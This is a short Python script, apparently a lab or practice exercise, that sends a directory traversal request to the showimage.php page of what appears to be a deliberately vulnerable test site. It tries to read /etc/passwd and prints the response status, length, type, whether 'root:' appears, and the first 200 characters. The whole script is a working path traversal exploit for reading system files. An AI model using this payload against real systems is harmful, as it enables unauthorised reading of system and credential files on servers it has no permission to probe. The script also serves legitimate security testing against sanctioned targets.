import requests

url = "http://testphp.vulnweb.com/showimage.php?file=../../etc/passwd"
r = requests.get(url)

print(f"Status: {r.status_code}")
print(f"Length: {len(r.content)}")
print(f"Type: {r.headers.get('Content-Type')}")
print(f"Has 'root:': {'root:' in r.text}")
print(f"\nFirst 200 chars:")
print(r.text[:200])
